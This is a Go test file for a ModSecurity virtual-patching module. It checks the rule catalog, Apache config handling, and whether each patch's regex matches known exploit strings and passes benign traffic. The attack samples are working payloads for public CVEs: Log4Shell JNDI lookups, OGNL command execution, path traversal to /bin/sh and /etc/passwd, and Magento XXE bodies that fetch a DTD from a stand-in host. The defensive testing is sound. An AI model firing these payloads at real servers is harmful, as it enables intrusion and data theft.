package modsecurity

import (
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
)

var (
	ruleIDRe   = regexp.MustCompile(`\bid:(\d+)`)
	operatorRe = regexp.MustCompile(`^\s*SecRule \S+ "@rx (.*?)" "`)
	bodyVarRe  = regexp.MustCompile(`SecRule \S*\b(?:REQUEST_BODY|ARGS|ARGS_POST|ARGS_NAMES|FILES|XML)\b`)
	transRe    = regexp.MustCompile(`\bt:[A-Za-z]+`)
)

// splitRules cuts an entry into its SecRules: a rule starts at a line that
// is not indented, its chained rules follow indented by four spaces.
func splitRules(rule string) [][]string {
	var rules [][]string
	for _, l := range strings.Split(rule, "\n") {
		if strings.HasPrefix(l, "    ") && len(rules) > 0 {
			rules[len(rules)-1] = append(rules[len(rules)-1], l)
			continue
		}
		rules = append(rules, []string{l})
	}
	return rules
}

// patchDenyRule is the rule of the entry that blocks; the others are helpers.
func patchDenyRule(rule string) []string {
	for _, r := range splitRules(rule) {
		if strings.Contains(r[0], ",deny,") {
			return r
		}
	}
	return nil
}

func TestVirtualPatchCatalog(t *testing.T) {
	all, err := VirtualPatches()
	if err != nil {
		t.Fatalf("catalog does not parse: %v", err)
	}
	if len(all) < 6 || len(all) > 20 {
		t.Errorf("catalog has %d entries, want 6-20", len(all))
	}
	seenRule, seenID := map[string]bool{}, map[int]bool{}
	cveRe := regexp.MustCompile(`^CVE-\d{4}-\d{4,}$`)
	for _, p := range all {
		if seenRule[p.RuleID] {
			t.Errorf("duplicate rule_id %s", p.RuleID)
		}
		seenRule[p.RuleID] = true
		if p.RuleID != "vp-"+strings.ToLower(p.CVE) {
			t.Errorf("%s: rule_id does not match cve %s", p.RuleID, p.CVE)
		}
		if !cveRe.MatchString(p.CVE) || p.Title == "" || len(p.Webservers) == 0 {
			t.Errorf("%s: incomplete entry %+v", p.RuleID, p)
		}
		if strings.Contains(p.Rule, "SecRuleEngine") {
			t.Errorf("%s: must not change the engine", p.RuleID)
		}
		// One rule (with its chain) denies; any other is a phase 1 helper
		// that only keeps the request body readable for it, and comes first.
		rules := splitRules(p.Rule)
		for i, r := range rules {
			chains := 0
			for j, l := range r {
				if want := map[bool]string{true: "SecRule ", false: "    SecRule "}[j == 0]; !strings.HasPrefix(l, want) {
					t.Errorf("%s: unexpected line %q", p.RuleID, l)
				}
				chains += strings.Count(l, ",chain")
			}
			if len(r) != chains+1 {
				t.Errorf("%s: %d lines for %d chained rules", p.RuleID, len(r), chains)
			}
			if ids := ruleIDRe.FindAllString(strings.Join(r, "\n"), -1); len(ids) != 1 {
				t.Errorf("%s: rule %d has %d ids, want 1", p.RuleID, i, len(ids))
			}
			if i == len(rules)-1 {
				if !strings.Contains(r[0], ",deny,") {
					t.Errorf("%s: last rule must deny", p.RuleID)
				}
				// The request body is read after phase 1.
				if bodyVarRe.MatchString(strings.Join(r, "\n")) && !strings.Contains(r[0], ",phase:2,") {
					t.Errorf("%s: reads the request body before phase 2", p.RuleID)
				}
				continue
			}
			if len(r) != 1 || !strings.Contains(r[0], ",phase:1,pass,nolog,noauditlog,") || !strings.HasSuffix(r[0], `,ctl:forceRequestBodyVariable=On"`) {
				t.Errorf("%s: helper rule %q", p.RuleID, r[0])
			}
		}
		for _, m := range ruleIDRe.FindAllStringSubmatch(p.Rule, -1) {
			id, _ := strconv.Atoi(m[1])
			if id < 9920000 || id > 9929998 || seenID[id] {
				t.Errorf("%s: rule id %d out of range or reused", p.RuleID, id)
			}
			seenID[id] = true
		}
	}
}

// The operators are PCRE in ModSecurity; Go's regexp accepts the subset used
// here, which lets the attack and benign samples run without Apache. The
// samples are the variables after the rule's transformations.
func TestVirtualPatchMatches(t *testing.T) {
	cases := map[string]struct{ attack, benign []string }{
		"vp-cve-2021-41773": {
			attack: []string{"/cgi-bin/.%2e/.%2e/.%2e/bin/sh", "/icons/.%2e/%2e%2e/etc/passwd", "/x/%2E%2E%2Fetc"},
			benign: []string{"/index.php?q=a.%2e/b", "/files/report.v2.pdf", "/a%20b/"},
		},
		"vp-cve-2021-42013": {
			attack: []string{"/cgi-bin/.%%32%65/.%%32%65/bin/sh", "/icons/%%32%65%%32%65/etc/passwd", "/cgi-bin/%2%65%2%65/x", "/x/.%%32e/y"},
			benign: []string{"/search?q=%252e", "/blog/100%25-done/"},
		},
		"vp-cve-2024-4577": {
			attack: []string{"%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", "a=1+%ads"},
			benign: []string{"name=Stra%C3%9Fe", "q=caf%C3%A9+%C2%AD", "page=2&sort=asc"},
		},
		"vp-cve-2021-44228": {
			attack: []string{"${jndi:ldap://x.example/a}", "${${lower:j}ndi:ldap://x/a}", "${${::-j}${::-n}di:rmi://x/a}", "${j${::-n}di:dns://x}", "${${env:NaN:-j}ndi:x}"},
			benign: []string{"price ${total}", "${HOME}/bin", "Mozilla/5.0 (X11; Linux x86_64)"},
		},
		"vp-cve-2022-26134": {
			attack: []string{"/${(#a=@org.apache.commons.io.IOUtils@toString(@java.lang.Runtime@getRuntime().exec(\"id\")))}/"},
			benign: []string{"/wiki/spaces/DOC/pages/1/Price+$100", "/index.php"},
		},
		"vp-cve-2023-22527": {
			attack: []string{"/template/aui/text-inline.vm", "/confluence/template/aui/TEXT-INLINE.vm"},
			benign: []string{"/template/aui/text-inline.vm.css", "/display/DOC/Home"},
		},
		"vp-cve-2017-5638": {
			attack: []string{"%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}", "${#context['xwork.MethodAccessor.denyMethodExecution']=false}"},
			benign: []string{"multipart/form-data; boundary=----WebKitFormBoundary7MA4", "application/json; charset=utf-8"},
		},
		"vp-cve-2023-23752": {
			attack: []string{"/api/index.php/v1/config/application", "/joomla/api/index.php/v1/users"},
			benign: []string{"/api/v1/users", "/index.php/component/content"},
		},
		"vp-cve-2024-34102": {
			attack: []string{"/rest/V1/guest-carts/1/estimate-shipping-methods", "/rest/all/V1/guest-carts/x/estimate-shipping-methods", "/shop/index.php/REST/default/V1/carts/mine", "/soap/default"},
			benign: []string{"/graphql", "/customer/account/loginPost/", "/restaurant/menu", "/checkout/cart/", "/api/rest/files/upload", "/wp-json/wp/v2/posts", "/soapbox/x"},
		},
		"vp-cve-2025-54236": {
			attack: []string{"/rest/default/V1/guest-carts/aB3d/order", "/rest/V1/carts/mine", "/customer/address_file/upload", "/default/customer/address_file/upload/", "/soap/default", "/soap"},
			benign: []string{"/graphql", "/checkout/onepage/success/", "/customers.html", "/customer/account/loginPost/", "/api/customer/files/upload", "/api/rest/files/"},
		},
	}
	// Samples for the chained rule's operator (the request body, argument
	// names, uploaded file names), after jsDecode (and htmlEntityDecode).
	chained := map[string]struct{ attack, benign []string }{
		"vp-cve-2024-34102": {
			attack: []string{
				// Assetnote/Searchlight PoC: inline XML with a parameter entity.
				`{"address":{"totalsReader":{"collectorList":{"totalCollector":{"sourceData":{"data":"<?xml version="1.0" ?> <!DOCTYPE r [ <!ELEMENT r ANY > <!ENTITY % sp SYSTEM "http://203.0.113.9:9999/dtd.xml"> %sp; %param1; ]> <r>&exfil;</r>","options":16}}}}}}`,
				// Nuclei template: remote document, dataIsURL.
				`{"address":{"totalsCollector":{"collectorList":{"totalCollector":{"sourceData":{"data":"http://203.0.113.9/xxe.xml","dataIsURL":true,"options":"12345678"}}}}}}`,
				"json.address.totalsReader.collectorList.totalCollector.sourceData.data",
				"json.address.x.sourceData",
				`<!DOCTYPE r SYSTEM "http://203.0.113.9/x.dtd"><r/>`,
				"<sourceData><data>x</data></sourceData>",
				// Each alternative alone.
				`{"x":{"dataIsURL":true}}`,
				`<!ENTITY x "y">`,
				`<!DOCTYPE r [<!ELEMENT r ANY>]><r/>`,
				`<!DOCTYPE r SYSTEM 'evil.dtd'>`,
				"json.a.dataIsURL",
			},
			benign: []string{
				`{"address":{"street":["Via Roma 1"],"city":"Cesena","region":"FC","country_id":"IT","postcode":"47521","firstname":"Mario","lastname":"Rossi","telephone":"0547000000","custom_attributes":[],"save_in_address_book":0}}`,
				`{"cartItem":{"sku":"24-MB01","qty":1,"quote_id":"9b2c7e"}}`,
				`{"page":{"content":"<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd"><p>sourceData is a word</p>"}}`,
				"<!DOCTYPE html><p>Hello</p>",
				`<!DOCTYPE html SYSTEM "about:legacy-compat"><p>Hi</p>`,
				"json.address.data_source",
				"json.product.custom_attributes.array_0.value",
			},
		},
		"vp-cve-2025-54236": {
			attack: []string{
				// Metasploit magento_sessionreaper trigger.
				`{"paymentMethod":{"paymentData":{"context":{"urlBuilder":{"session":{"sessionConfig":{"savePath":"media/customer_address/s/e"}}}}}}}`,
				"json.paymentMethod.paymentData.context.urlBuilder.session.sessionConfig.savePath",
				`{"quote":{"customerRepository":{"delegatedStorage":{"session":{"CustomerId":1}}}}}`,
				"<savePath>x</savePath>",
				// Each key alone.
				`{"a":{"sessionConfig":{}}}`,
				`{"a":{"savePath":"x"}}`,
				`{"a":{"urlBuilder":{}}}`,
				"json.a.sessionConfig",
				"sess_a",
				"sess_abcdefghijklmnopqrstu,vwx",
				// The session file uploaded to customer/address_file/upload
				// (Magento turns other characters into "_").
				"sess_0123456789abcdef0123456789abcdef",
				"SESS 0123456789abcdef0123456789abcdef",
				"../x/sess_0123456789abcdef0123456789abcdef",
			},
			benign: []string{
				`{"paymentMethod":{"method":"checkmo","po_number":null,"additional_data":null},"email":"mario@example.com"}`,
				`{"addressInformation":{"shipping_address":{"countryId":"IT"},"shipping_method_code":"flatrate","extension_attributes":{}}}`,
				"json.paymentMethod.additional_data.session_id",
				`{"product":{"name":"Session timer","description":"the session config savePath is saved"}}`,
				"visura camerale.pdf",
				"sess_report_2024.pdf",
				"session_0123456789abcdef0123456789abcdef",
				"form_key",
			},
		},
	}
	all, _ := VirtualPatches()
	for _, p := range all {
		c, ok := cases[p.RuleID]
		if !ok {
			t.Errorf("%s: no samples", p.RuleID)
			continue
		}
		deny := patchDenyRule(p.Rule)
		if deny == nil {
			t.Fatalf("%s: no deny rule", p.RuleID)
		}
		checkOperator(t, p.RuleID, deny[0], c.attack, c.benign)
		if c, ok := chained[p.RuleID]; ok {
			if len(deny) < 2 {
				t.Fatalf("%s: chained samples for a rule without a chain", p.RuleID)
			}
			checkOperator(t, p.RuleID+" (chained)", deny[1], c.attack, c.benign)
		} else if len(deny) > 1 && operatorRe.MatchString(deny[1]) {
			t.Errorf("%s: no samples for the chained @rx operator", p.RuleID)
		}
		// A helper must select the same requests as the rule it serves:
		// same variable, operator and transformations.
		selects := func(line string) string {
			m := operatorRe.FindStringSubmatch(line)
			if m == nil {
				return ""
			}
			return strings.Fields(line)[1] + " " + m[1] + " " + strings.Join(transRe.FindAllString(line, -1), ",")
		}
		for _, r := range splitRules(p.Rule) {
			if r[0] != deny[0] && (selects(r[0]) == "" || selects(r[0]) != selects(deny[0])) {
				t.Errorf("%s: helper selects other requests: %q", p.RuleID, r[0])
			}
		}
	}
}

func checkOperator(t *testing.T, name, line string, attack, benign []string) {
	t.Helper()
	m := operatorRe.FindStringSubmatch(line)
	if m == nil {
		t.Fatalf("%s: no @rx operator in %q", name, line)
	}
	re, err := regexp.Compile(m[1])
	if err != nil {
		t.Fatalf("%s: regex does not compile: %v", name, err)
	}
	for _, s := range attack {
		if !re.MatchString(s) {
			t.Errorf("%s: attack not matched: %q", name, s)
		}
	}
	for _, s := range benign {
		if re.MatchString(s) {
			t.Errorf("%s: benign matched: %q", name, s)
		}
	}
}

func TestRenderVirtualPatches(t *testing.T) {
	out := renderVirtualPatches([]string{"vp-cve-2021-44228", "nope", "vp-cve-2021-41773", "vp-cve-2021-44228"})
	if got := parseAppliedPatches(out); !slices.Equal(got, []string{"vp-cve-2021-41773", "vp-cve-2021-44228"}) {
		t.Errorf("applied: %v", got)
	}
	if strings.Contains(out, "nope") || strings.Count(out, "id:99200") != 2 {
		t.Errorf("unexpected render:\n%s", out)
	}
	if renderVirtualPatches(nil) != "" {
		t.Errorf("empty set renders a block")
	}
	if strings.Count(out, "id:9929999") != 1 || slices.Contains(parseAppliedPatches(out), "") {
		t.Errorf("probe rule missing or read as a patch:\n%s", out)
	}
}

func TestMergeBlockKeepsOtherContent(t *testing.T) {
	before := "# InfraFence dynamic rules\n# vpatch vp-cve-2024-4577\nSecRule ARGS \"@rx owner\" \"id:12345,deny\"\n"
	after := "\n# owner's line after\n"
	block := renderVirtualPatches([]string{"vp-cve-2021-41773"})

	merged := mergeBlock(before, block)
	if !strings.HasPrefix(merged, before) || !strings.HasSuffix(merged, block) {
		t.Fatalf("append:\n%s", merged)
	}
	// A "# vpatch" line outside the block is not ours.
	if got := parseAppliedPatches(merged); !slices.Equal(got, []string{"vp-cve-2021-41773"}) {
		t.Errorf("applied: %v", got)
	}
	merged += after
	re := mergeBlock(merged, renderVirtualPatches([]string{"vp-cve-2021-44228"}))
	if !strings.HasPrefix(re, before) || !strings.HasSuffix(re, after) || !slices.Equal(parseAppliedPatches(re), []string{"vp-cve-2021-44228"}) {
		t.Errorf("replace:\n%s", re)
	}
	if got := mergeBlock(re, ""); got != before+after {
		t.Errorf("remove left %q", got)
	}
	if mergeBlock(before, "") != before {
		t.Errorf("removing a missing block changed the file")
	}
	if got := mergeBlock("x", block); got != "x\n"+block {
		t.Errorf("no trailing newline: %q", got)
	}
}

func TestRuleEngine(t *testing.T) {
	dir := t.TempDir()
	main := filepath.Join(dir, "apache2.conf")
	modsec := filepath.Join(dir, "modsecurity.conf")
	vhost := filepath.Join(dir, "site.conf")
	os.WriteFile(main, []byte("ServerRoot /etc/apache2\n# SecRuleEngine Off\n"), 0644)
	os.WriteFile(modsec, []byte("SecRuleEngine DetectionOnly\nSecRequestBodyAccess On\n"), 0644)
	os.WriteFile(vhost, []byte("<VirtualHost *:80>\n  SecRuleEngine On\n</VirtualHost>\n"), 0644)
	out := "Included configuration files:\n  (*) " + main + "\n    (146) " + modsec + "\n      (12) " + vhost + "\nSyntax OK\n"

	files := parseIncludes(out)
	if !slices.Equal(files, []string{main, modsec, vhost}) {
		t.Fatalf("includes: %v", files)
	}
	if got := effectiveRuleEngine(files); got != "on" {
		t.Errorf("last wins: got %q", got)
	}
	if got := effectiveRuleEngine(files[:2]); got != "detectiononly" {
		t.Errorf("got %q, want detectiononly", got)
	}
	if got := effectiveRuleEngine(files[:1]); got != "" {
		t.Errorf("comment read as a directive: %q", got)
	}
}

func TestVirtualPatchesEnforced(t *testing.T) {
	dir := t.TempDir()
	conf := filepath.Join(dir, "modsecurity.conf")
	oldProbe, oldDump, oldWait := vpatchProbe, dumpIncludes, probeWait
	t.Cleanup(func() { vpatchProbe, dumpIncludes, probeWait = oldProbe, oldDump, oldWait })
	probeWait = 0
	dumpIncludes = func(*Engine) string { return "Included configuration files:\n  (*) " + conf + "\n" }
	e := &Engine{}

	for name, c := range map[string]struct {
		engine            string
		baseline, blocked int
		want              bool
	}{
		"on and blocked":                {"On", 200, 403, true},
		"detection only":                {"DetectionOnly", 200, 403, false},
		"off":                           {"Off", 200, 403, false},
		"probe not blocked":             {"On", 200, 200, false},
		"unknown engine, blocked":       {"", 200, 403, true},
		"no answer, engine on":          {"On", -1, -1, true},
		"no answer, engine unknown":     {"", -1, -1, false},
		"page is a 403, engine on":      {"On", 403, 403, true},
		"page is a 403, engine unknown": {"", 403, 403, false},
	} {
		content := ""
		if c.engine != "" {
			content = "SecRuleEngine " + c.engine + "\n"
		}
		os.WriteFile(conf, []byte(content), 0644)
		vpatchProbe = func(withHeader bool) int {
			if withHeader {
				return c.blocked
			}
			return c.baseline
		}
		ok, msg := e.VirtualPatchesEnforced()
		if ok != c.want || (!ok && !strings.HasPrefix(msg, IneffectiveMessage)) {
			t.Errorf("%s: got %v %q", name, ok, msg)
		}
	}
}

func TestSetVirtualPatchesKeepsUnknownContent(t *testing.T) {
	e, dir := fakeEngine(t)
	path := filepath.Join(dir, dynamicRules)
	own := "# InfraFence dynamic rules\nSecRule ARGS \"@rx owner\" \"id:12345,deny\"\n"
	os.WriteFile(path, []byte(own), 0644)
	if _, _, err := e.SetVirtualPatches([]string{"vp-cve-2021-41773"}); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(path); !strings.HasPrefix(string(b), own) {
		t.Errorf("apply changed the owner's content:\n%s", b)
	}
	if _, _, err := e.SetVirtualPatches(nil); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(path); string(b) != own {
		t.Errorf("remove left %q", b)
	}
}

// fakeEngine runs against a temp dir and a fake apachectl that fails the
// config test while dir/fail-configtest exists and logs graceful reloads.
func fakeEngine(t *testing.T) (*Engine, string) {
	dir := t.TempDir()
	ctl := filepath.Join(dir, "apachectl")
	script := "#!/bin/sh\ncase \"$1\" in\n" +
		"configtest) [ -e " + dir + "/fail-configtest ] && { echo 'Syntax error on line 3'; exit 1; }; exit 0;;\n" +
		"graceful) echo ok >>" + dir + "/graceful.log;;\nesac\n"
	if err := os.WriteFile(ctl, []byte(script), 0755); err != nil {
		t.Fatal(err)
	}
	os.WriteFile(filepath.Join(dir, dynamicRules), []byte("# InfraFence dynamic rules\n"), 0644)
	return &Engine{available: true, setUp: true, apachectl: ctl, modsecDir: dir}, dir
}

func reloads(dir string) int {
	b, _ := os.ReadFile(filepath.Join(dir, "graceful.log"))
	return strings.Count(string(b), "ok")
}

func TestSetVirtualPatches(t *testing.T) {
	e, dir := fakeEngine(t)
	path := filepath.Join(dir, dynamicRules)
	orig, _ := os.ReadFile(path)

	undo, changed, err := e.SetVirtualPatches([]string{"vp-cve-2021-41773"})
	if err != nil || !changed || undo == nil {
		t.Fatalf("apply: changed=%v err=%v", changed, err)
	}
	if got := e.AppliedVirtualPatches(); !slices.Equal(got, []string{"vp-cve-2021-41773"}) || reloads(dir) != 1 {
		t.Fatalf("applied %v, %d reloads", got, reloads(dir))
	}

	// Same set again: nothing written, no reload.
	if _, changed, err := e.SetVirtualPatches([]string{"vp-cve-2021-41773"}); err != nil || changed || reloads(dir) != 1 {
		t.Errorf("no-op: changed=%v err=%v reloads=%d", changed, err, reloads(dir))
	}

	// Undo puts the previous file back and reloads.
	if err := undo(); err != nil {
		t.Fatalf("undo: %v", err)
	}
	if b, _ := os.ReadFile(path); string(b) != string(orig) || reloads(dir) != 2 {
		t.Errorf("undo left %q, %d reloads", b, reloads(dir))
	}

	// A failed config test leaves the file as it was and does not reload.
	os.WriteFile(filepath.Join(dir, "fail-configtest"), nil, 0644)
	if _, _, err := e.SetVirtualPatches([]string{"vp-cve-2024-4577"}); err == nil || !strings.Contains(err.Error(), "Syntax error") {
		t.Errorf("config test failure not reported: %v", err)
	}
	if b, _ := os.ReadFile(path); string(b) != string(orig) || reloads(dir) != 2 {
		t.Errorf("failed config test left %q, %d reloads", b, reloads(dir))
	}
}

func TestSetVirtualPatchesNotActive(t *testing.T) {
	e, dir := fakeEngine(t)
	e.setUp = false
	if _, _, err := e.SetVirtualPatches([]string{"vp-cve-2021-41773"}); err != ErrNotActive {
		t.Errorf("got %v, want ErrNotActive", err)
	}
	if reloads(dir) != 0 || len(e.AppliedVirtualPatches()) != 0 {
		t.Errorf("changed something while not active")
	}

	// Removing an applied patch still works.
	os.WriteFile(filepath.Join(dir, dynamicRules), []byte(renderVirtualPatches([]string{"vp-cve-2021-41773", "vp-cve-2024-4577"})), 0644)
	if _, changed, err := e.SetVirtualPatches([]string{"vp-cve-2024-4577"}); err != nil || !changed {
		t.Fatalf("remove while not active: changed=%v err=%v", changed, err)
	}
	if got := e.AppliedVirtualPatches(); !slices.Equal(got, []string{"vp-cve-2024-4577"}) || reloads(dir) != 1 {
		t.Errorf("after remove: %v, %d reloads", got, reloads(dir))
	}
	if _, _, err := e.SetVirtualPatches([]string{"vp-cve-2024-4577", "vp-cve-2021-41773"}); err != ErrNotActive {
		t.Errorf("re-adding while not active: %v", err)
	}
}
